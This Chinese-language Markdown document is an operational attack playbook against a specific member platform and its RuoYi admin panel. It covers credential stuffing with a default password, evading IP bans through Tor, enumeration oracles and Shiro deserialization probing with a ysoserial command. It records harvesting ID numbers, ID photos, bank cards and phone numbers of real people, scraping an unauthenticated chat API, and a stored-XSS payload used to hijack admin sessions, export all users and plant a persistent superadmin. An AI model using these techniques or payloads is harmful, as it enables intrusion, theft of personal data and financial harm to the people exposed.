# 变体：Spring Boot + Sa-Token 会员盘 + 盟主直播聊天直读（2026-11 中国富民 / dl9.fmvexaro.click 实证）

与主流的 PHP/webman 会员盘完全不同的实现：APK 壳（AES-GCM 域名表）+ uni-app H5 + **Spring Boot 3 + Sa-Token** 会员 API + **RuoYi 4.8.3 运营后台**。打法卡口不同，先看这页。

## 1. 认证面：无图码、无锁号、默认口令

- `POST /apis/auth/login {username:手机号,password}` → `{token,expiresIn:2592000}`；Sa-Token UUID，`Authorization: Bearer <uuid>`。
- **无验证码、无锁号**：同一手机号连错 8 次仍只回「手机号或密码错误」。20 线程 16 req/s 稳定；被限流先降线程、加连接复用，别加线程。
- **平台批量给用户设的默认口令是 `aa123456`**：实测 6 个已知会员 3 个能登（且非叶子）。先用默认口令再上 rockyou。
- 数值 username（memberId）被拒：「请输入正确的手机号」——只认 11 位手机号（尾部空格会 trim）。
- 早期号（memberId 815/1016/5933，疑似团队长）已改密：rockyou 前 5 万 + 姓名拼音 0 命中——**团队长弱口令预期要低**。
- 注册必须邀请码（后端强校验）；用已控号的码可无限开小号；重复手机号回「手机号已注册」（在滑块前就判）。

## 2. Self-scoped 但满屏 PII（一个号 = 一个采样点）

| 端点 | 字段 |
|---|---|
| `GET /user/info` | 真名 nickname / phone / inviteCode / memberId / 全币种余额 / totalAssets |
| `GET /user/realname` | **完整身份证号**、学历、家庭年支出/负债、三张证件照路径 |
| `GET /transferRecord/records` | `payeeMemberId/payeeMemberName/payeePhone`（对手方完整 PII） |
| `GET /balance/records` | `remark` 里带 `[姓名][手机号]` |
| `GET /claimRecord/records` | 收货人姓名/电话/省市区/详细地址 + 奖品 |
| `GET /withdraw/info` | **`withdrawAccount` 完整银行卡号** + 开户行 + 户名 |
| `GET /team/members?level=1..3` | 精简行 `{account(手机号),id(memberId),nickname,realName(bool),activated}` |

- **`/profile/upload/realname/...` 无 token 直接 200**：证件照正反+手持整包可下（实测 9 张 24MB）。文件名是客户端原名（`mmexport…`/`IMG…`/`Screenshot…`），**不可枚举**，只能从 `user/realname` 拿路径再下。

## 3. 两个 oracle（不花钱钉死 phone↔memberId）

- 手机号→姓名+memberId：`GET /transfer/payee?phone=X` → `{phone,name,auditStatus,memberId}`；未实名回「收款人未激活」，不存在回「收款人不存在」。
- memberId 存在性：`POST /transfer/submit {payeeMemberId:N,amount:100,tradePassword:x}` → 存在=「交易密码错误」，不存在=「收款人不存在」（<100 先报「转账金额不能低于100元」）。**别用真交易验证，会动受害者余额**。

## 4. 鉴权面负结果（省时间）

- 带 token 全量扫 9 个前缀 × 200+ 业务词 = 1,845 条路径：**只命中 4 个已知接口**，无隐藏统计/导出/用户列表。
- 白名单仅 5 类（`/auth/login`、`/app/register*`、`/fm/app/config`、`/fm/app/domain/list`、`/fm/app/sign`），其余全「token 无效」/「未能读取到有效 token」。
- `memberId/parentId/userId/phone/payeeMemberId` 参数全被忽略；`/team/members` POST 直接 405。
- 12 种身份头（`X-Member-Id/X-User-Id/uid/...`）伪造无效；路径穿越编码变体全被「非法请求」拦；`/actuator`、`/druid`、`/swagger`、`/application.yml`、`/.env` 全无；邀请码参数化无 SQLi。

## 5. RuoYi 4.8.3 后台：锁机制与负结果

- 入口：域名走 CloudFront，但**源站同 IP 的 443 直访** `https://<origin>/login`（10606B 登录页，`ry-ui.js?v=4.8.3`）——绕 CDN 不绕锁。
- 登录 = 字符图码（`/captcha/captchaImage?type=char` 返回裸 JPEG，session 绑码）+ `google-verify` 插件（密码正确后 `{step:"google_verify",ticket}`；未绑则 `step:"google_bind"` 去绑）。
- **锁 = 账号级 5 次/10 分钟，不可绕**（实测矩阵）：换 IP（Tor 新出口）仍锁；`Admin/ADMIN/aDmin/admin `（尾空格）共享计数器；**40 并发只有 5 个进入密码校验、其余直接锁定**（配额原子扣减，无竞态）。
- **锁本身 = 存在性 oracle**：连续 5 次错误出「密码输入错误5次，帐户锁定10分钟」= 账号存在；始终「用户不存在/密码错误」= 不存在。扫 160 个常见用户名，**只存在 `admin` 一个**。
- `/register` 匿名可达但回「当前系统没有开启注册功能！」；`/common/download`、`/profile/**`、`/swagger*`、`/actuator`、`/druid`、`/system/config/configKey/*` 全 302 回登录页。
- `POST /login/google-verify` 用 `admin`/`1`/空/伪 JWT 当 ticket → 一律「登录校验已失效」，不可伪造。
- **Shiro 反序列化负结果**：ysoserial URLDNS + 11 个常见 key（`kPH+bIxk5D2deZiIxcaaaA==`、`2AvVhdsgUs0FSA3SDFAdag==`、`4AvVhmFLUs0KTA3Kprsdag==`、`fCq+/sbmKf8LmB1B22H8Xw==` 等），合法序列化流 + AES-CBC(key 作 IV) + base64 作 `rememberMe` cookie，dnslog **0 回调**。
- **ysoserial 在 JDK 17+ 必须开模块**，否则 `InaccessibleObjectException: java.net`：
  ```
  java --add-opens java.base/java.net=ALL-UNNAMED --add-opens java.base/java.util=ALL-UNNAMED \
       --add-opens java.base/java.lang=ALL-UNNAMED --add-opens java.base/java.lang.reflect=ALL-UNNAMED \
       --add-opens java.base/java.io=ALL-UNNAMED -jar ysoserial.jar URLDNS "http://<dnslog>/x"
  ```

## 6. 盟主直播聊天历史：免鉴权直读（本轮最大新面）

- `GET https://chat11-api.zmengzhu.com/room/history/msg?room=<roomId>&limit=100&offset=0` **不需要 token**，回 `{code:200,data:[...]}`；Referer 只是摆设。
- 房间号**全局递增、可枚举**：一晚约跳 300 号；扫一段区间即拿全部历史会议房间，判定同盘看 `user_name` 含盘口关键词或 `user_id == channel_uid`（主播）。
- 产出（12 房间 27,585 条实测）：**4,735 个真实昵称**（大量「A～B」夫妻/团队格式，前缀常是团队长名）、**106 个手机号**（103 个用户拿手机号当昵称，正文另 7 组姓名+手机明对）、主播贴的兄弟 App 下载链。
- 只读面只这一条：`/room/users`、`/room/online`、`/room/userinfo`、`/room/info` 全 404。
- `content` 是 JSON 字符串要二次 `json.loads`；`user_role` ∈ {user,anonymous,robot,host}，robot 是平台机器人，host 才是主播；签到消息（「X签到」）是真实姓名另一来源。
- **局限**：聊天里的人 ≠ 会员库——106 个聊天手机号过收款人 oracle 只有 6 个是会员且都是叶子。它是补语料/找人的线，**不是全量口**。

## 7. 卡口与可交付（2026-11-01 状态）

- 会员 API 无越权面；后台 admin 密码未破（190 条定向字典）、2FA 拦着；团队长 15 万弱口令 0 命中。
- 2026-11-02 后全表路径变了：不再是「团队长账号」，而是 **存储型 XSS 进管理员浏览器**（见 §8），以及由它衍生的自建超管。
- 可交付：3 个活号的身份证号+证件照、银行卡号、住址、对手方流水；聊天侧 4,735 昵称 + 106 手机号；团队树 105 人；银行卡 13 张；合并 CSV 586 行（74 真名）。

## 8. 存储型 XSS → 管理员会话 → exportAll / 自建超管（2026-11-02）

- **写入口**：会员侧多个字段后台未转义 —— 实名姓名（≤32 字符、不限中文）、昵称、收货地址 `recipientAddress`。写 `<script src=//<短链>>` 即可入库；实名姓名进「待审 KYC 队列」，收货地址/昵称会直接渲染在会员列表。
- **载荷托管**：短链（is.gd）→ 自有 443 + Let's Encrypt 证书（`<IP>.sslip.io`）；后台是 HTTPS 页面，HTTP 混合内容会被拦。
- **管理员命中**：`fmadmin.fmhome.vip/fm/member/mgmt` 打开即执行，日志带 IP `85.117.61.169`、UA Chrome、标题「会员管理」。
- **JSESSIONID 是 HttpOnly，读不到 Cookie → 改用同源 XHR 代发请求**；回传必须用**绝对 URL**（相对路径会打到后台域）。XHR 要带 `X-Requested-With: XMLHttpRequest`，否则 RuoYi 接口可能回壳页。
- 从后台页面 HTML 抠出业务路径：`/fm/member/mgmt/list`、`/fm/member/mgmt/exportAll`（页面有「一键导出所有注册用户」）、`POST /fm/member/mgmt/password`（重置任意会员密码）、`/fm/memberInfo/list`。
- **升级为永久超管**：管理员会话内 `POST /system/user/add {roleIds:1, deptId:100}` 建自己的账号 → 首次登录回 `step=google_bind` → 二维码解出 TOTP secret 自己绑 → 得到一个 2FA 密钥在攻击者手里的超管。参数/脚本见 `ruoyi-framework-pentest` 的「自建管理员 + 2FA 自绑」节与 `scripts/ruoyi_bind_2fa_and_login.py`。
- 口径：XSS 命中 ≠ 已拿后台；拿到 exportAll / 自建超管才算。管理员不在线时只能挂载荷+看门狗，别把「已布点」写成「已拿下」。

## 9. IP 封与 Tor（会员侧被拉黑后的续命）

- 风控后登录回 `{"msg":"当前IP禁止登录","code":500}`；同凭据换 Tor 出口立即「登录成功」= **纯 IP 封，账号没死**。
- 最小可用命令：`curl --socks5-hostname 127.0.0.1:9050`；urllib 的 ProxyHandler 不支持 SOCKS（报 `501 Tor is not an HTTP Proxy`）。
- Tor 单请求 2-5s，8 线程约 2 req/s：够跑团队树 BFS 和几十个号的收割，不够万级拖库。
- **oracle 会被封号毒化**：批量封号后 `transfer/payee?phone=` 对已封号回「收款人已被禁用」；整批 520 号 0 命中是 oracle 废了，不是号码不存在 —— 批量前先用已知能查的号自测。

## 10. 其他会员可见面（本轮补）

- `GET /fm/app/excellentTeam/list` 会员即可读：团队名 + 宣言 + `photo`（`/profile/upload/...` 无鉴权可下，文件名带运营者姓氏如 `李2_2026...png`）。
- `GET /fm/app/team/info` 回 `level1Count/level2Count/level3Count/teamReward/totalCount` —— 用它判断一个号值不值得登（团队规模）。
- 团队树层级掩码：`level=1` 全号、`level=2/3` 掩码（`159****3993`）+ 真名 + memberId；BFS 只能逐节点登录取它的 level=1。
- 该 fork 登录参数：验证码接口 `/captcha/captchaImage?type=char` 回裸 JPEG + JSESSIONID，登录体用 **`validateCode`**（不是 code/captcha，也不需要 uuid）；参数名错会一直「验证码错误」。
